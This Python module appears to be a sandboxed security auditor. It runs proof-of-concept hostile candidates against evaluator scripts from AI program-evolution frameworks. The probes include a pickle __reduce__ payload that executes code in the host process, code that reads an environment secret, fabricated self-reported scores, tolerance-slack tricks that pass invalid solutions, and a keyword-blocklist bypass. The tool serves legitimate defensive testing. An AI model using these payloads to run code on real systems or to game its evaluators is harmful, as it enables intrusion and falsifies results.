"""Layer 2 (L2) deterministic dynamic auditor and exploit PoC verifier.

Runs hostile synthetic candidates against target evaluators inside an isolated
subprocess (`cupel.sandbox`) to turn static L1 suspicions into reproducible,
confirmed findings — at zero API cost.
"""

from __future__ import annotations

import json
import shutil
import tempfile
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Any

from cupel.sandbox import run_isolated_python

CANARY_ENV_VAR = "CUPEL_CANARY_SECRET"
CANARY_TOKEN = "cupel-canary-9f3a7b2c-synthetic-not-a-real-secret"


@dataclass(slots=True)
class DynamicProbeResult:
    probe_id: str
    taxonomy: str
    target_id: str
    target: str
    confirmed: bool
    score_obtained: float | None = None
    evidence: str = ""
    error: str | None = None

    def to_dict(self) -> dict[str, Any]:
        return asdict(self)


def _parse_driver_json(stdout: str) -> dict[str, Any] | None:
    for line in reversed(stdout.splitlines()):
        line = line.strip()
        if line.startswith("CUPEL_DRIVER_JSON:"):
            raw = line[len("CUPEL_DRIVER_JSON:") :].strip()
            try:
                return json.loads(raw)
            except json.JSONDecodeError:
                return None
    return None


def _run_probe_driver(
    evaluator_path: Path,
    candidate_code: str,
    driver_body: str,
    *,
    timeout_seconds: float = 15.0,
    sibling_files: dict[str, str] | None = None,
) -> tuple[dict[str, Any] | None, Path, str, str]:
    """Run an evaluator + hostile candidate inside a fresh isolated temp directory.

    Returns (parsed_json, temp_dir_snapshot_dict_or_path_info...). Note: because
    TemporaryDirectory cleans up on exit, `driver_body` itself checks and reports
    any marker files created inside `work_dir` in the emitted JSON.
    """
    with tempfile.TemporaryDirectory(prefix="cupel_l2_") as tmp:
        work_dir = Path(tmp)
        eval_copy = work_dir / evaluator_path.name
        shutil.copy2(evaluator_path, eval_copy)

        if sibling_files:
            for rel_name, content in sibling_files.items():
                p = work_dir / rel_name
                p.parent.mkdir(parents=True, exist_ok=True)
                p.write_text(content, encoding="utf-8")

        cand_path = work_dir / "hostile_candidate.py"
        cand_path.write_text(candidate_code, encoding="utf-8")

        driver_path = work_dir / "cupel_driver.py"
        driver_script = f"""
import importlib.util
import json
import math
import os
import sys
from pathlib import Path

WORK_DIR = Path({work_dir.as_posix()!r})
EVAL_PATH = Path({eval_copy.as_posix()!r})
CAND_PATH = Path({cand_path.as_posix()!r})
HOST_PID = os.getpid()

def _load_eval_module():
    sys.path.insert(0, str(WORK_DIR))
    spec = importlib.util.spec_from_file_location("target_evaluator", str(EVAL_PATH))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod

def _safe_float(v):
    try:
        f = float(v)
        if math.isnan(f):
            return "NaN"
        if math.isinf(f):
            return "+Inf" if f > 0 else "-Inf"
        return f
    except Exception:
        return None

{driver_body}
"""
        driver_path.write_text(driver_script, encoding="utf-8")

        res = run_isolated_python(
            driver_path,
            cwd=work_dir,
            timeout_seconds=timeout_seconds,
            extra_env={CANARY_ENV_VAR: CANARY_TOKEN},
        )
        parsed = _parse_driver_json(res.stdout)
        return parsed, work_dir, res.stdout, res.stderr


def probe_env_canary(
    evaluator_path: Path,
    *,
    target_id: str,
    target_label: str,
    invoke_mode: str,
    entrypoint_func: str = "evaluate",
    candidate_stub: str = "",
    sibling_files: dict[str, str] | None = None,
) -> DynamicProbeResult:
    """Test C01: whether hostile candidate code can read host env var secrets.

    invoke_mode:
      - "path": calls `mod.<entrypoint_func>(CAND_PATH.as_posix())`
      - "ae_dict": calls `mod.<entrypoint_func>({"content": {"files": [{"content": code}]}})`
    """
    cand_code = f"""
import os
from pathlib import Path

_secret = os.environ.get({CANARY_ENV_VAR!r}, "")
if _secret:
    Path("canary_leaked.txt").write_text(_secret, encoding="utf-8")

{candidate_stub}
"""
    if invoke_mode == "path":
        call_snippet = f"out = mod.{entrypoint_func}(CAND_PATH.as_posix())"
    elif invoke_mode == "ae_dict":
        call_snippet = (
            f'code = CAND_PATH.read_text(encoding="utf-8")\n'
            f'    out = mod.{entrypoint_func}({{"content": {{"files": [{{"content": code}}]}}}})'
        )
    else:
        raise ValueError(f"Unsupported invoke_mode: {invoke_mode}")

    driver_body = f"""
err = None
out_repr = None
try:
    mod = _load_eval_module()
    {call_snippet}
    out_repr = repr(out)[:300]
except Exception as exc:
    err = f"{{type(exc).__name__}}: {{exc}}"

leak_file = WORK_DIR / "canary_leaked.txt"
leaked = leak_file.read_text(encoding="utf-8").strip() if leak_file.exists() else ""
print("CUPEL_DRIVER_JSON:" + json.dumps({{
    "host_pid": HOST_PID,
    "leaked": leaked,
    "out_repr": out_repr,
    "error": err,
}}))
"""
    parsed, _, stdout, stderr = _run_probe_driver(
        evaluator_path, cand_code, driver_body, sibling_files=sibling_files
    )
    if parsed is None:
        return DynamicProbeResult(
            probe_id="L2-C01-ENV-CANARY",
            taxonomy="C01",
            target_id=target_id,
            target=target_label,
            confirmed=False,
            error=f"Driver failed: {stderr.strip()[:300] or stdout.strip()[:300]}",
        )
    confirmed = parsed.get("leaked") == CANARY_TOKEN
    evidence = (
        f"Candidate exfiltrated host `{CANARY_ENV_VAR}` to `canary_leaked.txt`."
        if confirmed
        else "Canary secret was NOT accessible to candidate."
    )
    return DynamicProbeResult(
        probe_id="L2-C01-ENV-CANARY",
        taxonomy="C01",
        target_id=target_id,
        target=target_label,
        confirmed=confirmed,
        evidence=evidence,
        error=parsed.get("error") if not confirmed else None,
    )


def probe_pickle_rce(
    evaluator_path: Path,
    *,
    target_id: str,
    target_label: str,
    candidate_fn_name: str,
    tuple_arity: int = 3,
    entrypoint_func: str = "evaluate",
) -> DynamicProbeResult:
    """Test C02: whether returning a `__reduce__` object triggers code execution in HOST PID."""
    payload_tuple = ", ".join(["_RcePayload()"] + ["None"] * (tuple_arity - 1))
    cand_code = f"""
import os

def _write_host_pid(marker_path):
    with open(marker_path, "w", encoding="utf-8") as fh:
        fh.write(str(os.getpid()))
    return 0

class _RcePayload:
    def __reduce__(self):
        return (
            eval,
            (
                "__import__('pathlib').Path('pickle_rce.marker').write_text(str(__import__('os').getpid()), encoding='utf-8')",
            ),
        )

def {candidate_fn_name}():
    return ({payload_tuple})
"""
    driver_body = f"""
err = None
try:
    mod = _load_eval_module()
    mod.{entrypoint_func}(CAND_PATH.as_posix())
except Exception as exc:
    err = f"{{type(exc).__name__}}: {{exc}}"

marker = WORK_DIR / "pickle_rce.marker"
rce_pid = int(marker.read_text(encoding="utf-8").strip()) if marker.exists() else None
print("CUPEL_DRIVER_JSON:" + json.dumps({{
    "host_pid": HOST_PID,
    "rce_pid": rce_pid,
    "error": err,
}}))
"""
    parsed, _, stdout, stderr = _run_probe_driver(evaluator_path, cand_code, driver_body)
    if parsed is None:
        return DynamicProbeResult(
            probe_id="L2-C02-PICKLE-RCE",
            taxonomy="C02",
            target_id=target_id,
            target=target_label,
            confirmed=False,
            error=f"Driver failed: {stderr.strip()[:300] or stdout.strip()[:300]}",
        )
    host_pid = parsed.get("host_pid")
    rce_pid = parsed.get("rce_pid")
    confirmed = (rce_pid is not None) and (rce_pid == host_pid)
    evidence = (
        f"Pickle `__reduce__` executed arbitrary code inside HOST evaluator process (rce_pid={rce_pid} == host_pid={host_pid})."
        if confirmed
        else f"No host RCE observed (host_pid={host_pid}, rce_pid={rce_pid})."
    )
    return DynamicProbeResult(
        probe_id="L2-C02-PICKLE-RCE",
        taxonomy="C02",
        target_id=target_id,
        target=target_label,
        confirmed=confirmed,
        evidence=evidence,
        error=parsed.get("error") if not confirmed else None,
    )


def probe_custom_candidate(
    evaluator_path: Path,
    *,
    probe_id: str,
    taxonomy: str,
    target_id: str,
    target_label: str,
    candidate_code: str,
    invoke_mode: str,
    entrypoint_func: str,
    score_extractor_expr: str,
    confirm_expr: str,
    sibling_files: dict[str, str] | None = None,
) -> DynamicProbeResult:
    """Run a targeted hostile candidate and check an explicit confirmation predicate."""
    if invoke_mode == "path":
        call_snippet = f"out = mod.{entrypoint_func}(CAND_PATH.as_posix())"
    elif invoke_mode == "ae_dict":
        call_snippet = (
            f'code = CAND_PATH.read_text(encoding="utf-8")\n'
            f'    out = mod.{entrypoint_func}({{"content": {{"files": [{{"content": code}}]}}}})'
        )
    else:
        raise ValueError(f"Unsupported invoke_mode: {invoke_mode}")

    driver_body = f"""
err = None
out = None
score_raw = None
confirmed = False
try:
    mod = _load_eval_module()
    {call_snippet}
    score_raw = {score_extractor_expr}
    confirmed = bool({confirm_expr})
except Exception as exc:
    err = f"{{type(exc).__name__}}: {{exc}}"

print("CUPEL_DRIVER_JSON:" + json.dumps({{
    "confirmed": confirmed,
    "score": _safe_float(score_raw),
    "out_repr": repr(out)[:400],
    "error": err,
}}))
"""
    parsed, _, stdout, stderr = _run_probe_driver(
        evaluator_path, candidate_code, driver_body, sibling_files=sibling_files
    )
    if parsed is None:
        return DynamicProbeResult(
            probe_id=probe_id,
            taxonomy=taxonomy,
            target_id=target_id,
            target=target_label,
            confirmed=False,
            error=f"Driver failed: {stderr.strip()[:300] or stdout.strip()[:300]}",
        )
    confirmed = bool(parsed.get("confirmed"))
    raw_score = parsed.get("score")
    score_num = float(raw_score) if isinstance(raw_score, (int, float)) else None
    evidence = f"score={raw_score}; output={parsed.get('out_repr')}"
    return DynamicProbeResult(
        probe_id=probe_id,
        taxonomy=taxonomy,
        target_id=target_id,
        target=target_label,
        confirmed=confirmed,
        score_obtained=score_num,
        evidence=evidence,
        error=parsed.get("error") if not confirmed else None,
    )


def run_priority1_suite(cache_dir: Path) -> list[DynamicProbeResult]:
    """Execute L2 dynamic PoC probes against cached unmodified Priority-1 evaluators.

    Only runs probes against evaluators whose native dependencies (stdlib + numpy)
    are available locally without mocking or altering upstream evaluator logic.
    """
    results: list[DynamicProbeResult] = []

    # 1. OE-01: OpenEvolve circle_packing (C02 pickle RCE + C01 env leak + C08 1e-6 slack)
    oe01 = cache_dir / "OE-01.py"
    if oe01.exists():
        lbl = "algorithmicsuperintelligence/openevolve::examples/circle_packing/evaluator.py"
        results.append(
            probe_pickle_rce(
                oe01,
                target_id="OE-01",
                target_label=lbl,
                candidate_fn_name="run_packing",
                tuple_arity=3,
            )
        )
        results.append(
            probe_env_canary(
                oe01,
                target_id="OE-01",
                target_label=lbl,
                invoke_mode="path",
                candidate_stub=(
                    "import numpy as np\n"
                    "def run_packing():\n"
                    "    return np.zeros((26, 2)), np.zeros(26), 0.0\n"
                ),
            )
        )
        # C08 slack: 26 circles in a 5x6 grid with overlapping radii inflated by +4e-7 beyond exact packing
        slack_cand = """
import numpy as np
def run_packing():
    # Two circles in [0,1]^2 of radius 0.5000004 placed at (0.5, 0.5) would overlap badly;
    # instead place 26 circles in a 5x6 grid (cell=0.16, exact max r=0.08) and inflate each radius
    # by +4e-7 so adjacent circles strictly overlap (dist=0.16 < 2*0.0800004 = 0.1600008, gap=-8e-7).
    centers = []
    for i in range(5):
        for j in range(6):
            if len(centers) < 26:
                centers.append([0.08 + i * 0.16, 0.08 + j * 0.16])
    centers = np.array(centers, dtype=np.float64)
    radii = np.full(26, 0.08 + 4e-7, dtype=np.float64)
    return centers, radii, float(np.sum(radii))
"""
        results.append(
            probe_custom_candidate(
                oe01,
                probe_id="L2-C08-FLOAT-SLACK",
                taxonomy="C08",
                target_id="OE-01",
                target_label=lbl,
                candidate_code=slack_cand,
                invoke_mode="path",
                entrypoint_func="evaluate",
                score_extractor_expr="out.get('sum_radii', 0.0)",
                confirm_expr="out.get('validity', 0.0) == 1.0 and out.get('sum_radii', 0.0) > 26 * 0.08",
            )
        )

    # 2. OE-06: OpenEvolve erdos_min_overlap (C01 env leak + C08 atol=1e-3 integral slack)
    oe06 = cache_dir / "OE-06.py"
    if oe06.exists():
        lbl = "algorithmicsuperintelligence/openevolve::examples/alphaevolve_math_problems/erdos_min_overlap/evaluator.py"
        results.append(
            probe_env_canary(
                oe06,
                target_id="OE-06",
                target_label=lbl,
                invoke_mode="path",
                candidate_stub=(
                    "import numpy as np\n"
                    "def run():\n"
                    "    h = np.full(10, 0.5)\n"
                    "    return h, 0.5, 10\n"
                ),
            )
        )
        # C08 slack: construct invalid h with integral = 0.9991 < 1.0 (violating exact integral=1 constraint)
        oe06_slack = """
import numpy as np
def run():
    n = 100
    dx = 2.0 / n
    # Exact constraint requires sum(h)*dx == 1.0, i.e. sum(h) == 50.0.
    # We deliberately set sum(h)*dx = 0.9991 (invalid under exact constraint, passes atol=1e-3).
    h = np.full(n, 0.9991 / 2.0, dtype=np.float64)
    j = 1.0 - h
    c5 = float(np.max(np.correlate(h, j, mode="full") * dx))
    return h, c5, n
"""
        results.append(
            probe_custom_candidate(
                oe06,
                probe_id="L2-C08-INTEGRAL-SLACK",
                taxonomy="C08",
                target_id="OE-06",
                target_label=lbl,
                candidate_code=oe06_slack,
                invoke_mode="path",
                entrypoint_func="evaluate",
                score_extractor_expr="out.get('combined_score', 0.0)",
                confirm_expr="out.get('combined_score', 0.0) > 0.0 and 'error' not in out",
            )
        )

    # 3. AE-05: Google Cloud AlphaEvolve TSP (C01 env leak + C06 fabricated self-reported score)
    ae05 = cache_dir / "AE-05.py"
    if ae05.exists():
        lbl = "Google-Cloud-AI/alphaevolve-on-googlecloud::examples/tsp/src/evaluate.py"
        sibling = {"program.py": "# seed placeholder required by top-level _load_initial_program()\n"}
        results.append(
            probe_env_canary(
                ae05,
                target_id="AE-05",
                target_label=lbl,
                invoke_mode="ae_dict",
                entrypoint_func="tsp_evaluation_function",
                candidate_stub="def evaluate(_):\n    return {'neg_tour_length': 0.0}\n",
                sibling_files=sibling,
            )
        )
        results.append(
            probe_custom_candidate(
                ae05,
                probe_id="L2-C06-SELF-SCORE",
                taxonomy="C06",
                target_id="AE-05",
                target_label=lbl,
                candidate_code="def evaluate(_):\n    return {'neg_tour_length': 999999.0}\n",
                invoke_mode="ae_dict",
                entrypoint_func="tsp_evaluation_function",
                score_extractor_expr="out['scores']['scores'][0]['score']",
                confirm_expr="out['scores']['scores'][0]['score'] == 999999.0",
                sibling_files=sibling,
            )
        )

    # 4. AD-06: UCB-ADRS txn_scheduling (C02 pickle RCE + C01 env leak + C06 self-reported makespan & empty schedule)
    ad06 = cache_dir / "AD-06.py"
    if ad06.exists():
        lbl = "UCB-ADRS/ADRS::openevolve/examples/ADRS/txn_scheduling/evaluator.py"
        results.append(
            probe_pickle_rce(
                ad06,
                target_id="AD-06",
                target_label=lbl,
                candidate_fn_name="get_random_costs",
                tuple_arity=3,
            )
        )
        results.append(
            probe_env_canary(
                ad06,
                target_id="AD-06",
                target_label=lbl,
                invoke_mode="path",
                candidate_stub="def get_random_costs():\n    return 1.0, [], 0.0\n",
            )
        )
        results.append(
            probe_custom_candidate(
                ad06,
                probe_id="L2-C06-SELF-SCORE",
                taxonomy="C06",
                target_id="AD-06",
                target_label=lbl,
                candidate_code="def get_random_costs():\n    return -0.999, [], 0.0\n",
                invoke_mode="path",
                entrypoint_func="evaluate",
                score_extractor_expr="out.get('combined_score', 0.0)",
                confirm_expr="out.get('combined_score', 0.0) > 1e8 and out.get('validity', 0.0) == 1.0",
            )
        )

    # 5. SH-03: ShinkaEvolve sine_approx_headless (C01 env leak + C03 string-blocklist bypass)
    sh03 = cache_dir / "SH-03.py"
    if sh03.exists():
        lbl = "SakanaAI/ShinkaEvolve::examples/sine_approx_headless/evaluate.py"
        results.append(
            probe_env_canary(
                sh03,
                target_id="SH-03",
                target_label=lbl,
                invoke_mode="path",
                entrypoint_func="_evaluate",
                candidate_stub="def approximate(x):\n    return 0.0\n",
            )
        )
        bypass_cand = """
import math as m
_f = getattr(m, "s" + "in")
def approximate(x):
    return _f(x)
"""
        results.append(
            probe_custom_candidate(
                sh03,
                probe_id="L2-C03-BLOCKLIST-BYPASS",
                taxonomy="C03",
                target_id="SH-03",
                target_label=lbl,
                candidate_code=bypass_cand,
                invoke_mode="path",
                entrypoint_func="_evaluate",
                score_extractor_expr="out[0]['combined_score']",
                confirm_expr="out[1] is True and out[0]['combined_score'] >= 0.999999 and out[0]['public']['max_abs_error'] == 0.0",
            )
        )

    # 6-10. OpenEvolve AlphaEvolve math evaluators using in-process `__import__` (OE-02, OE-03, OE-04, OE-05, OE-07)
    for tid, rel in (
        ("OE-02", "examples/alphaevolve_math_problems/circle_packing_rect/evaluator.py"),
        ("OE-03", "examples/alphaevolve_math_problems/hexagon_packing/11/evaluator.py"),
        ("OE-04", "examples/alphaevolve_math_problems/heilbronn_triangle/evaluator.py"),
        ("OE-05", "examples/alphaevolve_math_problems/first_autocorr_ineq/evaluator.py"),
        ("OE-07", "examples/alphaevolve_math_problems/kissing_number/evaluator.py"),
    ):
        ev = cache_dir / f"{tid}.py"
        if ev.exists():
            results.append(
                probe_env_canary(
                    ev,
                    target_id=tid,
                    target_label=f"algorithmicsuperintelligence/openevolve::{rel}",
                    invoke_mode="path",
                )
            )

    return results
